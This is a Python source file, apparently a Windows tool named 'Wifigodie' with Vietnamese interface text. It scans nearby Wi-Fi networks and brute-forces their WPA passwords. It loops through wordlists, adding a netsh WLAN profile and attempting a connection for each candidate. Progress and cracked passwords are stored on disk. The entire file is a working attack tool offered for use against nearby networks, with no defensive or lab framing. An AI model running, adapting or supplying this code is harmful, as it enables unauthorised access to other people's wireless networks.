import html
import os
import re
import subprocess
import sys
import tempfile
import time
from pathlib import Path

os.system("")

GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"

BASE_DIR = (
    Path(sys.executable).resolve().parent
    if getattr(sys, "frozen", False)
    else Path(__file__).resolve().parent
)
PASS_DIR = BASE_DIR / "Pass"
RESULTS_DIR = BASE_DIR / "Results"
LOGS_FILE = RESULTS_DIR / "logs.txt"
CORRECTS_FILE = RESULTS_DIR / "corrects.txt"

CREDIT_ASCII = rf"""{GREEN}
 ████████╗ ██████╗  █████╗ ███╗   ██╗ ██████╗██████╗ ███████╗ █████╗ ████████╗ ██████╗ ██████╗ 
 ╚══██╔══╝██╔═══██╗██╔══██╗████╗  ██║██╔════╝██╔══██╗██╔════╝██╔══██╗╚══██╔══╝██╔═══██╗██╔══██╗
    ██║   ██║   ██║███████║██╔██╗ ██║██║     ██████╔╝█████╗  ███████║   ██║   ██║   ██║██████╔╝
    ██║   ██║   ██║██╔══██║██║╚██╗██║██║     ██╔══██╗██╔══╝  ██╔══██║   ██║   ██║   ██║██╔══██╗
    ██║   ╚██████╔╝██║  ██║██║ ╚████║╚██████╗██║  ██║███████╗██║  ██║   ██║   ╚██████╔╝██║  ██║
    ╚═╝    ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝   ╚═╝    ╚═════╝ ╚═╝  ╚═╝
{RESET}"""


def show_credit(subtitle: str = ""):
    print(CREDIT_ASCII.rstrip())
    if subtitle:
        print(f"{YELLOW}   >>> {subtitle} <<<{RESET}")
    print()


def natural_key(path: Path):
    return [
        int(part) if part.isdigit() else part.lower()
        for part in re.split(r"(\d+)", path.name)
    ]


def format_duration(seconds: float) -> str:
    total_sec = int(seconds)
    mins, secs = divmod(total_sec, 60)
    hours, mins = divmod(mins, 60)
    if hours > 0:
        return f"{hours:02d}:{mins:02d}:{secs:02d}"
    return f"{mins:02d}:{secs:02d}"


# ==========================================
# QUẢN LÝ LƯU TRỮ RESULTS (logs & corrects)
# ==========================================
def ensure_results_files():
    RESULTS_DIR.mkdir(parents=True, exist_ok=True)
    if not LOGS_FILE.exists():
        LOGS_FILE.write_text("", encoding="utf-8")
    if not CORRECTS_FILE.exists():
        CORRECTS_FILE.write_text("", encoding="utf-8")


def load_logs() -> dict[tuple[str, str], tuple[int, int]]:
    ensure_results_files()
    logs = {}
    for line in LOGS_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
        line = line.strip()
        if not line:
            continue
        m = re.match(
            r"^Wi-Fi:\s*(.+?)\s*\|\s*File:\s*(.+?)\s*\|\s*Đã test:\s*(\d+)/(\d+)$",
            line,
        )
        if m:
            ssid, rel_path, tested, total = m.groups()
            logs[(ssid, rel_path)] = (int(tested), int(total))
    return logs


def save_log_progress(ssid: str, pass_file: Path, tested: int, total: int):
    logs = load_logs()
    rel_path = pass_file.relative_to(BASE_DIR).as_posix()
    logs[(ssid, rel_path)] = (tested, total)

    lines = [
        f"Wi-Fi: {s} | File: {f} | Đã test: {t}/{tot}"
        for (s, f), (t, tot) in logs.items()
    ]
    LOGS_FILE.write_text("\n".join(lines) + ("\n" if lines else ""), encoding="utf-8")


def get_saved_progress(ssid: str, pass_file: Path) -> tuple[int, int]:
    logs = load_logs()
    rel_path = pass_file.relative_to(BASE_DIR).as_posix()
    return logs.get((ssid, rel_path), (0, 0))


def load_corrects() -> dict[str, dict]:
    ensure_results_files()
    corrects = {}
    for line in CORRECTS_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
        line = line.strip()
        if not line:
            continue
        m = re.match(
            r"^Wi-Fi:\s*(.+?)\s*\|\s*Mật khẩu:\s*(.+?)\s*\|\s*Thời gian:\s*(.+?)\s*\|\s*Tổng thời gian:\s*(.+)$",
            line,
        )
        if m:
            ssid, pwd, found_at, duration = m.groups()
            corrects[ssid] = {
                "password": pwd,
                "found_at": found_at,
                "duration": duration,
            }
    return corrects


def save_correct_password(ssid: str, password: str, found_at: str, duration: str):
    corrects = load_corrects()
    corrects[ssid] = {
        "password": password,
        "found_at": found_at,
        "duration": duration,
    }
    lines = [
        f"Wi-Fi: {s} | Mật khẩu: {info['password']} | Thời gian: {info['found_at']} | Tổng thời gian: {info['duration']}"
        for s, info in corrects.items()
    ]
    CORRECTS_FILE.write_text("\n".join(lines) + ("\n" if lines else ""), encoding="utf-8")


# ==========================================
# ĐIỀU KHIỂN CARD MẠNG WINDOWS (NETSH WLAN)
# ==========================================
def run_cmd(args: list[str], timeout: float = 5.0) -> str:
    try:
        res = subprocess.run(
            args,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="ignore",
            timeout=timeout,
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
        )
        return (res.stdout or "") + "\n" + (res.stderr or "")
    except Exception as e:
        return f"ERROR: {e}"


def get_wifi_interface() -> str | None:
    out = run_cmd(["netsh", "wlan", "show", "interfaces"])
    for line in out.splitlines():
        m = re.match(r"^\s*Name\s*:\s*(.+)$", line, re.IGNORECASE)
        if m:
            return m.group(1).strip()
    return None


def scan_wifi() -> list[dict]:
    out = run_cmd(["netsh", "wlan", "show", "networks", "mode=bssid"], timeout=8.0)

    if "location" in out.lower() and "permission" in out.lower():
        print(
            f"{YELLOW}[Cảnh báo] Windows đang tắt quyền Vị trí (Location). "
            f"Hãy bật Settings -> Privacy & security -> Location để quét Wi-Fi.{RESET}"
        )
        return []

    networks = {}
    current_ssid = None
    current_auth = "WPA2"
    current_signal = 0

    for raw_line in out.splitlines():
        line = raw_line.strip()

        ssid_match = re.match(r"^SSID\s+\d+\s*:\s*(.*)$", line, re.IGNORECASE)
        if ssid_match:
            if current_ssid:
                prev = networks.get(current_ssid)
                if not prev or current_signal > prev["signal_val"]:
                    networks[current_ssid] = {
                        "ssid": current_ssid,
                        "signal_val": current_signal,
                        "signal": f"{current_signal}%",
                        "security": current_auth,
                    }
            current_ssid = ssid_match.group(1).strip()
            current_auth = "WPA2"
            current_signal = 0
            continue

        if not current_ssid:
            continue

        auth_match = re.match(r"^Authentication\s*:\s*(.+)$", line, re.IGNORECASE)
        if auth_match:
            auth_raw = auth_match.group(1).strip().upper()
            if "WPA3" in auth_raw:
                current_auth = "WPA3"
            elif "WPA2" in auth_raw:
                current_auth = "WPA2"
            elif "WPA" in auth_raw:
                current_auth = "WPA"
            elif "OPEN" in auth_raw:
                current_auth = "OPEN"
            else:
                current_auth = auth_raw
            continue

        sig_match = re.match(r"^Signal\s*:\s*(\d+)%", line, re.IGNORECASE)
        if sig_match:
            val = int(sig_match.group(1))
            if val > current_signal:
                current_signal = val

    if current_ssid:
        prev = networks.get(current_ssid)
        if not prev or current_signal > prev["signal_val"]:
            networks[current_ssid] = {
                "ssid": current_ssid,
                "signal_val": current_signal,
                "signal": f"{current_signal}%",
                "security": current_auth,
            }

    return list(networks.values())


def is_ssid_visible(ssid: str) -> tuple[bool, int]:
    out = run_cmd(["netsh", "wlan", "show", "networks", "mode=bssid"], timeout=5.0)
    found = False
    best_signal = 0
    in_target = False

    for raw_line in out.splitlines():
        line = raw_line.strip()
        ssid_match = re.match(r"^SSID\s+\d+\s*:\s*(.*)$", line, re.IGNORECASE)
        if ssid_match:
            in_target = ssid_match.group(1).strip() == ssid
            if in_target:
                found = True
            continue

        if in_target:
            sig_match = re.match(r"^Signal\s*:\s*(\d+)%", line, re.IGNORECASE)
            if sig_match:
                val = int(sig_match.group(1))
                if val > best_signal:
                    best_signal = val

    return found, best_signal


def display_wifi_table(networks: list[dict], corrects: dict[str, dict]) -> list[dict]:
    unknown_nets = sorted(
        [n for n in networks if n["ssid"] not in corrects],
        key=lambda x: x["signal_val"],
        reverse=True,
    )
    known_nets = sorted(
        [n for n in networks if n["ssid"] in corrects],
        key=lambda x: x["signal_val"],
        reverse=True,
    )

    ordered_list = []

    print("\n" + "=" * 75)
    print(f"{CYAN}>>> DANH SÁCH WI-FI CHƯA BIẾT MẬT KHẨU ({len(unknown_nets)} mạng){RESET}")
    print("=" * 75)
    if unknown_nets:
        top_strong = {id(n) for n in unknown_nets[:3]}
        top_weak = {id(n) for n in unknown_nets[-3:]} if len(unknown_nets) >= 3 else set()

        print(f"{'STT':<5} | {'Tên Wifi':<30} | {'Tín Hiệu':<12} | {'Chuẩn'}")
        print("-" * 75)
        for net in unknown_nets:
            ordered_list.append(net)
            idx = len(ordered_list)
            color = (
                GREEN
                if id(net) in top_strong
                else (RED if id(net) in top_weak else RESET)
            )
            print(
                f"{color}{idx:<5} | {net['ssid']:<30} | {net['signal']:<12} | {net['security'].upper()}{RESET}"
            )
    else:
        print("(Không có mạng Wi-Fi mới nào chưa biết mật khẩu)")
    print(f"\n{YELLOW}Không thấy full list wifi? Hãy tắt wifi và bật lại !{RESET}")

    print("\n" + "=" * 95)
    print(f"{GREEN}>>> DANH SÁCH WI-FI ĐÃ BIẾT MẬT KHẨU ({len(known_nets)} mạng){RESET}")
    print("=" * 95)
    if known_nets:
        print(
            f"{'STT':<5} | {'Tên Wifi':<26} | {'Tín Hiệu':<10} | {'Mật khẩu đúng & Thời gian'}"
        )
        print("-" * 95)
        for net in known_nets:
            ordered_list.append(net)
            idx = len(ordered_list)
            info = corrects[net["ssid"]]
            right_col = (
                f"Pass: {info['password']} (Lúc: {info['found_at']} | Tổng: {info['duration']})"
            )
            print(
                f"{GREEN}{idx:<5} | {net['ssid']:<26} | {net['signal']:<10} | {right_col}{RESET}"
            )
    else:
        print("(Chưa có mạng Wi-Fi nào trong vùng quét được lưu mật khẩu)")
    print("=" * 95)

    return ordered_list


# ==========================================
# CHỌN FILE MẬT KHẨU & BẬT/TẮT LOOP
# ==========================================
def get_file_progress_label(ssid: str, file_path: Path, logs: dict) -> str:
    rel_path = file_path.relative_to(BASE_DIR).as_posix()
    if (ssid, rel_path) in logs:
        tested, total = logs[(ssid, rel_path)]
        color = GREEN if tested >= total else YELLOW
        return f" {color}(đã test {tested}/{total}){RESET}"
    return ""


def format_loop_status(loop_enabled: bool) -> str:
    if loop_enabled:
        return f"{GREEN}Loop: bật{RESET}"
    return f"{RED}Loop: tắt{RESET}"


def choose_password_file(target_ssid: str) -> tuple[Path | None, bool]:
    if not PASS_DIR.exists():
        print(f"{RED}[Lỗi] Không tìm thấy thư mục: {PASS_DIR}{RESET}")
        return None, False

    loop_enabled = False

    while True:
        logs = load_logs()
        folders = sorted([d for d in PASS_DIR.iterdir() if d.is_dir()], key=natural_key)
        root_files = sorted([f for f in PASS_DIR.glob("*.txt")], key=natural_key)

        if not folders and not root_files:
            print(f"{RED}[Lỗi] Thư mục 'Pass/' hiện đang trống!{RESET}")
            return None, loop_enabled

        print(
            f"\n=== CHỌN NGUỒN MẬT KHẨU CHO '{target_ssid}' TRONG 'Pass/' [{format_loop_status(loop_enabled)}] ==="
        )
        options = []
        for d in folders:
            options.append(("dir", d))
            print(f"{len(options)}. [Thư mục] {d.name}/")
        for f in root_files:
            options.append(("file", f))
            prog = get_file_progress_label(target_ssid, f, logs)
            print(f"{len(options)}. [File]    {f.name}{prog}")

        choice = input(
            "\nNhập STT hoặc gõ tên thư mục/file (gõ 'l' để bật/tắt Loop): "
        ).strip()
        if not choice:
            print(f"{RED}[Lỗi] Không được để trống! Vui lòng nhập lại.{RESET}")
            continue

        if choice.lower() == "l":
            loop_enabled = not loop_enabled
            continue

        if (PASS_DIR / choice).is_file():
            return PASS_DIR / choice, loop_enabled
        if (PASS_DIR / f"{choice}.txt").is_file():
            return PASS_DIR / f"{choice}.txt", loop_enabled

        selected_dir = None
        if choice.isdigit() and 1 <= int(choice) <= len(options):
            kind, selected = options[int(choice) - 1]
            if kind == "file":
                return selected, loop_enabled
            selected_dir = selected
        elif (PASS_DIR / choice).is_dir():
            selected_dir = PASS_DIR / choice
        else:
            matched_dir = next(
                (d for d in folders if d.name.lower() == choice.lower()), None
            )
            if matched_dir:
                selected_dir = matched_dir
            else:
                print(
                    f"{RED}[Lỗi] Không tìm thấy STT hoặc tên '{choice}'! Vui lòng nhập lại.{RESET}"
                )
                continue

        while True:
            logs = load_logs()
            txt_files = sorted([f for f in selected_dir.glob("*.txt")], key=natural_key)
            if not txt_files:
                print(
                    f"{RED}[Lỗi] Thư mục 'Pass/{selected_dir.name}/' không có file .txt nào!{RESET}"
                )
                break

            print(
                f"\n=== CHỌN FILE TRONG 'Pass/{selected_dir.name}/' [{format_loop_status(loop_enabled)}] ==="
            )
            for idx, f in enumerate(txt_files, start=1):
                prog = get_file_progress_label(target_ssid, f, logs)
                print(f"{idx}. {f.name}{prog}")

            file_choice = input(
                "\nNhập STT hoặc gõ tên file (gõ 'l' bật/tắt Loop, 'b' quay lại): "
            ).strip()
            if not file_choice:
                print(f"{RED}[Lỗi] Không được để trống! Vui lòng nhập lại.{RESET}")
                continue
            if file_choice.lower() == "l":
                loop_enabled = not loop_enabled
                continue
            if file_choice.lower() == "b":
                break

            if file_choice.isdigit() and 1 <= int(file_choice) <= len(txt_files):
                return txt_files[int(file_choice) - 1], loop_enabled

            target_name = (
                file_choice if file_choice.endswith(".txt") else f"{file_choice}.txt"
            )
            matched_file = next(
                (f for f in txt_files if f.name.lower() == target_name.lower()), None
            )
            if matched_file:
                return matched_file, loop_enabled

            print(
                f"{RED}[Lỗi] Không tìm thấy file '{file_choice}'! Vui lòng nhập lại.{RESET}"
            )


# ==========================================
# KẾT NỐI VÀ KIỂM TRA MẬT KHẨU CHỐNG BÁO ẢO
# ==========================================
def build_wlan_profile_xml(ssid: str, password: str, security: str = "WPA2") -> str:
    safe_ssid = html.escape(ssid)
    safe_pass = html.escape(password)
    hex_ssid = ssid.encode("utf-8").hex().upper()
    auth_tag = "WPA3SAE" if security.upper() == "WPA3" else "WPA2PSK"

    return f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{safe_ssid}</name>
    <SSIDConfig>
        <SSID>
            <hex>{hex_ssid}</hex>
            <name>{safe_ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <autoSwitch>false</autoSwitch>
    <MSM>
        <security>
            <authEncryption>
                <authentication>{auth_tag}</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{safe_pass}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""


def get_interface_status(interface_name: str) -> tuple[str, str]:
    out = run_cmd(["netsh", "wlan", "show", "interfaces"], timeout=3.0)
    state = ""
    current_ssid = ""
    in_target_iface = False

    for raw_line in out.splitlines():
        line = raw_line.strip()
        name_m = re.match(r"^Name\s*:\s*(.+)$", line, re.IGNORECASE)
        if name_m:
            in_target_iface = name_m.group(1).strip() == interface_name
            continue

        if not in_target_iface:
            continue

        state_m = re.match(r"^State\s*:\s*(.+)$", line, re.IGNORECASE)
        if state_m:
            state = state_m.group(1).strip().lower()
            continue

        ssid_m = re.match(r"^SSID\s*:\s*(.+)$", line, re.IGNORECASE)
        if ssid_m:
            current_ssid = ssid_m.group(1).strip()
            continue

    return state, current_ssid


def delete_profile(ssid: str, interface_name: str):
    run_cmd(
        ["netsh", "wlan", "delete", "profile", f"name={ssid}", f"interface={interface_name}"]
    )


def try_password_pc(
    ssid: str, password: str, security: str, interface_name: str, temp_xml_path: str
) -> tuple[str, str]:
    if len(password) < 8 or len(password) > 63:
        return "SKIP", "Bỏ qua (độ dài mật khẩu Wi-Fi phải từ 8-63 ký tự)"

    visible, sig_pct = is_ssid_visible(ssid)
    if not visible:
        return "UNREACHABLE", f"Không bắt được sóng '{ssid}' (Sóng quá yếu hoặc ngoài vùng phủ sóng)"

    xml_content = build_wlan_profile_xml(ssid, password, security)
    Path(temp_xml_path).write_text(xml_content, encoding="utf-8")

    add_out = run_cmd(
        [
            "netsh",
            "wlan",
            "add",
            "profile",
            f"filename={temp_xml_path}",
            f"interface={interface_name}",
        ]
    )
    if "added on interface" not in add_out.lower() and "được thêm" not in add_out.lower():
        return "UNREACHABLE", f"Không nạp được profile ({add_out.strip()})"

    conn_out = run_cmd(
        [
            "netsh",
            "wlan",
            "connect",
            f"name={ssid}",
            f"ssid={ssid}",
            f"interface={interface_name}",
        ]
    )
    if (
        "completed successfully" not in conn_out.lower()
        and "thành công" not in conn_out.lower()
    ):
        delete_profile(ssid, interface_name)
        return "UNREACHABLE", f"Card mạng từ chối kết nối ({conn_out.strip()})"

    time.sleep(0.8)
    seen_handshake = False

    for _ in range(18):
        state, current_ssid = get_interface_status(interface_name)

        if state == "connected" and current_ssid == ssid:
            return "SUCCESS", ""

        if state in ("authenticating", "associating", "connecting") and (
            not current_ssid or current_ssid == ssid
        ):
            seen_handshake = True
        elif seen_handshake and state == "disconnected":
            delete_profile(ssid, interface_name)
            return "WRONG_PASS", ""

        time.sleep(0.25)

    delete_profile(ssid, interface_name)

    if not seen_handshake:
        return (
            "UNREACHABLE",
            f"Sóng quá yếu ({sig_pct}%), card mạng không thể bắt tay với router để nhập mật khẩu",
        )

    return "WRONG_PASS", ""


def main():
    show_credit("Wifigodie - Credit: https://github.com/ToanCreator/")

    if os.name != "nt":
        print(f"{RED}[Lỗi] Script này sử dụng 'netsh wlan' dành riêng cho Windows!{RESET}")
        return

    ensure_results_files()

    interface_name = get_wifi_interface()
    if not interface_name:
        print(f"{RED}[Lỗi] Không tìm thấy card mạng Wi-Fi nào trên PC này!{RESET}")
        return

    print(f"{CYAN}[Hệ thống] Sử dụng card Wi-Fi: {interface_name}{RESET}")

    start_run = time.time()
    temp_fd, temp_xml_path = tempfile.mkstemp(prefix="wlan_prof_", suffix=".xml")
    os.close(temp_fd)

    try:
        target_security = "WPA2"
        target_ssid = ""

        while True:
            print("Đang quét danh sách Wi-Fi từ card mạng PC...")
            networks = scan_wifi()
            corrects = load_corrects()

            if networks:
                ordered_nets = display_wifi_table(networks, corrects)
                wifi_choice = input(
                    "\nNhập STT Wi-Fi muốn kết nối (hoặc gõ chính xác tên Wi-Fi, gõ 'r' để quét lại): "
                ).strip()

                if not wifi_choice:
                    print(f"{RED}[Lỗi] Không được để trống! Vui lòng nhập lại.{RESET}")
                    continue
                if wifi_choice.lower() == "r":
                    continue

                if wifi_choice.isdigit():
                    idx_num = int(wifi_choice)
                    if 1 <= idx_num <= len(ordered_nets):
                        selected_net = ordered_nets[idx_num - 1]
                        target_ssid = selected_net["ssid"]
                        target_security = selected_net["security"]
                        break
                    else:
                        print(
                            f"{RED}[Lỗi] STT '{idx_num}' không nằm trong danh sách (1-{len(ordered_nets)})! Vui lòng nhập lại.{RESET}"
                        )
                        continue
                else:
                    matched_net = next(
                        (n for n in ordered_nets if n["ssid"] == wifi_choice), None
                    )
                    target_ssid = wifi_choice
                    if matched_net:
                        target_security = matched_net["security"]
                    break
            else:
                wifi_choice = input("Nhập chính xác tên Wi-Fi (SSID): ").strip()
                if not wifi_choice:
                    print(f"{RED}[Lỗi] Tên Wi-Fi không được để trống!{RESET}")
                    continue
                target_ssid = wifi_choice
                break

        selected_file, loop_enabled = choose_password_file(target_ssid)
        if not selected_file:
            return

        if loop_enabled:
            sibling_files = sorted(
                [f for f in selected_file.parent.glob("*.txt")], key=natural_key
            )
            start_file_idx = sibling_files.index(selected_file)
            file_queue = sibling_files[start_file_idx:] + sibling_files[:start_file_idx]
        else:
            file_queue = [selected_file]

        delete_profile(target_ssid, interface_name)

        print(
            f"\n{CYAN}[Bắt đầu] Mục tiêu: '{target_ssid}' ({target_security}) | Chế độ: {format_loop_status(loop_enabled)}{RESET}"
        )
        print("Nhấn Ctrl + C trên CMD bất cứ lúc nào để dừng.\n")

        start_run = time.time()

        while True:
            for pass_path in file_queue:
                passwords = [
                    p.strip()
                    for p in pass_path.read_text(encoding="utf-8", errors="ignore").splitlines()
                    if p.strip()
                ]
                if not passwords:
                    print(f"{YELLOW}[Bỏ qua] File '{pass_path.name}' đang trống!{RESET}")
                    continue

                total_passwords = len(passwords)
                prev_tested, _ = get_saved_progress(target_ssid, pass_path)

                if 0 < prev_tested < total_passwords:
                    start_idx = prev_tested
                    print(
                        f"{CYAN}[File: {pass_path.name}] Tiếp tục từ tiến trình cũ: {prev_tested + 1} -> {total_passwords}.{RESET}"
                    )
                elif prev_tested >= total_passwords:
                    start_idx = 0
                    print(
                        f"{YELLOW}[File: {pass_path.name}] Đã hoàn thành {prev_tested}/{total_passwords} trước đó -> Chạy lại từ 1 -> {total_passwords}.{RESET}"
                    )
                else:
                    start_idx = 0
                    print(
                        f"{CYAN}[File: {pass_path.name}] Bắt đầu thử {total_passwords} mật khẩu.{RESET}"
                    )

                idx = start_idx
                while idx < total_passwords:
                    pwd = passwords[idx]
                    current_num = idx + 1
                    now_str = time.strftime("%H:%M")

                    print(
                        f"{CYAN}[{now_str}]{RESET} [{pass_path.name} | {current_num}/{total_passwords}] Đang thử: {pwd} ...",
                        end=" ",
                        flush=True,
                    )

                    status, msg = try_password_pc(
                        target_ssid, pwd, target_security, interface_name, temp_xml_path
                    )
                    t_total = format_duration(time.time() - start_run)

                    if status == "SUCCESS":
                        save_log_progress(target_ssid, pass_path, current_num, total_passwords)
                        found_timestamp = time.strftime("%H:%M:%S %d/%m/%Y")
                        save_correct_password(target_ssid, pwd, found_timestamp, t_total)
                        print(f"{GREEN}-> THÀNH CÔNG! [{t_total}]{RESET}")
                        print(
                            f"\n{GREEN}[KẾT QUẢ] Mật khẩu của '{target_ssid}' là: {pwd} "
                            f"(Tìm thấy lúc: {found_timestamp} | Tổng thời gian: {t_total}){RESET}"
                        )
                        print(f"{CYAN}[Đã lưu] Kết quả đã được ghi vào 'Results/corrects.txt'.{RESET}")
                        show_credit("KẾT NỐI THÀNH CÔNG - Credit: https://github.com/ToanCreator/")
                        return

                    elif status == "WRONG_PASS":
                        save_log_progress(target_ssid, pass_path, current_num, total_passwords)
                        print(f"{RED}-> Sai mk [{t_total}]{RESET}")
                        idx += 1

                    elif status == "SKIP":
                        save_log_progress(target_ssid, pass_path, current_num, total_passwords)
                        print(f"{YELLOW}-> {msg} [{t_total}]{RESET}")
                        idx += 1

                    elif status == "UNREACHABLE":
                        print(f"{YELLOW}-> LỖI SÓNG: {msg} [{t_total}]{RESET}")
                        print(
                            f"{YELLOW}   [Tự động thử lại] Đang chờ 3 giây để thử lại mật khẩu '{pwd}'...{RESET}"
                        )
                        time.sleep(3.0)

                print(
                    f"{GREEN}[Hoàn tất file] Đã thử xong '{pass_path.name}' ({total_passwords}/{total_passwords}).{RESET}\n"
                )

            if not loop_enabled:
                t_end = format_duration(time.time() - start_run)
                print(
                    f"Đã thử hết danh sách trong '{selected_file.name}' sau [{t_end}] nhưng không khớp mật khẩu nào."
                )
                show_credit("HOÀN TẤT CHƯƠNG TRÌNH - Credit: https://github.com/ToanCreator/")
                break
            else:
                print(
                    f"{CYAN}[Loop: bật] Đã chạy hết tất cả file trong thư mục '{selected_file.parent.name}/'. Tiếp tục quay vòng lại từ đầu...{RESET}\n"
                )

    except KeyboardInterrupt:
        now_stop = time.strftime("%H:%M")
        t_stop = format_duration(time.time() - start_run)
        print(
            f"\n\n{YELLOW}[{now_stop}] [ĐÃ DỪNG] Bạn đã hủy tiến trình (Tổng thời gian: {t_stop}). Tiến độ đã được lưu vào Results/logs.txt.{RESET}"
        )
        show_credit("CHƯƠNG TRÌNH ĐÃ DỪNG - Credit: https://github.com/ToanCreator/")
    finally:
        if os.path.exists(temp_xml_path):
            try:
                os.remove(temp_xml_path)
            except Exception:
                pass


if __name__ == "__main__":
    main()